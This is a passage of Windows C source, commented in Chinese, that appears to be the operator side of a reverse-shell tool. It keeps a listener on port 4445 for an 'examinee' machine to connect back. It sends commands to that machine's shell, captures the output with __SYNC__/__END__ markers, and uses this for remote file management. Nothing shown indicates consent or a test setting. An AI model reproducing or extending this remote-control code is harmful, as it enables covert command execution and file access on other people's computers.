                    while (nc < need) nc *= 2;
                    if (nc > (size_t)16 * 1024 * 1024) nc = 16 * 1024 * 1024;
                    g_stuCap = realloc(g_stuCap, nc);
                    g_stuCapCap = nc;
                }
                if (g_stuCapLen + (size_t)n < g_stuCapCap) {
                    memcpy(g_stuCap + g_stuCapLen, buf, n);
                    g_stuCapLen += n;
                    g_stuCap[g_stuCapLen] = 0;
                }
                captured = 1;
            }
            LeaveCriticalSection(&g_stuCapLock);
            if (!captured) {
                char *out = malloc(n + 1);
                if (!out) continue;
                memcpy(out, buf, n);
                out[n] = 0;
                PostMessageA(g_main, WM_STUDENTOUT, 0, (LPARAM)out);
            }
        }
    }
    /* 只由仍持有该 socket 的线程收尾，避免切换考生时误关新连接 */
    if (g_student == s) {
        g_student = INVALID_SOCKET;
        closesocket(s);
        stu_log("[!] 考生 shell 已断开");
        PostMessageA(g_main, WM_STUDENTBACK, 0, 0);
    }
    return 0;
}
void student_send_cmd(const char *cmd) {
    char buf[4096];
    if (g_student == INVALID_SOCKET) return;
    snprintf(buf, sizeof(buf), "%s\r\n", cmd);
    send(g_student, buf, (int)strlen(buf), 0);
}

/* 取消正在等待的考生回连 / 关闭当前考生 shell。返回列表、重复下发前都调用，
 * 否则旧监听还占着 4445，新的一次 bind 会失败，表现为“返回后再也连不上”。 */
void stu_cancel(void) {
    SOCKET srv, st;
    EnterCriticalSection(&g_stuLock);
    srv = g_stuSrv;
    g_stuSrv = INVALID_SOCKET;
    st = g_student;
    g_student = INVALID_SOCKET;
    LeaveCriticalSection(&g_stuLock);
    if (srv != INVALID_SOCKET) closesocket(srv);
    if (st != INVALID_SOCKET) closesocket(st);
}

static int stu_cap_wait(const char *pat, DWORD ms) {
    DWORD w = 0;
    int ok = 0;
    while (w < ms) {
        Sleep(50);
        w += 50;
        EnterCriticalSection(&g_stuCapLock);
        ok = g_stuCap && strstr(g_stuCap, pat);
        LeaveCriticalSection(&g_stuCapLock);
        if (ok) break;
    }
    return ok;
}

/* 在考生 shell 上执行一条命令并抓取输出（文件管理用）。 */
int stu_exec(const char *cmd, char **out, DWORD timeoutMs) {
    int seen = 0;
    char *copy = NULL, line[4200];
    if (!g_stuInited) stu_init();
    EnterCriticalSection(&g_stuIo);
    if (g_student == INVALID_SOCKET) {
        LeaveCriticalSection(&g_stuIo);
        return 0;
    }
    EnterCriticalSection(&g_stuCapLock);
    g_stuCapLen = 0;
    g_stuCapOn = 1;
    if (g_stuCap) g_stuCap[0] = 0;
    LeaveCriticalSection(&g_stuCapLock);

    student_send_cmd("echo __SYNC__");
    stu_cap_wait("__SYNC__", 3000);

    EnterCriticalSection(&g_stuCapLock);
    g_stuCapLen = 0;
    if (g_stuCap) g_stuCap[0] = 0;
    LeaveCriticalSection(&g_stuCapLock);

    snprintf(line, sizeof(line), "%s & echo __END__", cmd);
    student_send_cmd(line);
    seen = stu_cap_wait("__END__", timeoutMs);

    EnterCriticalSection(&g_stuCapLock);
    g_stuCapOn = 0;
    if (g_stuCap && g_stuCapLen) {
        copy = malloc(g_stuCapLen + 1);
        if (copy) {
            memcpy(copy, g_stuCap, g_stuCapLen);
            copy[g_stuCapLen] = 0;
        }
    }
    LeaveCriticalSection(&g_stuCapLock);
    if (out) *out = copy;
    else free(copy);
    LeaveCriticalSection(&g_stuIo);
    return seen;
}
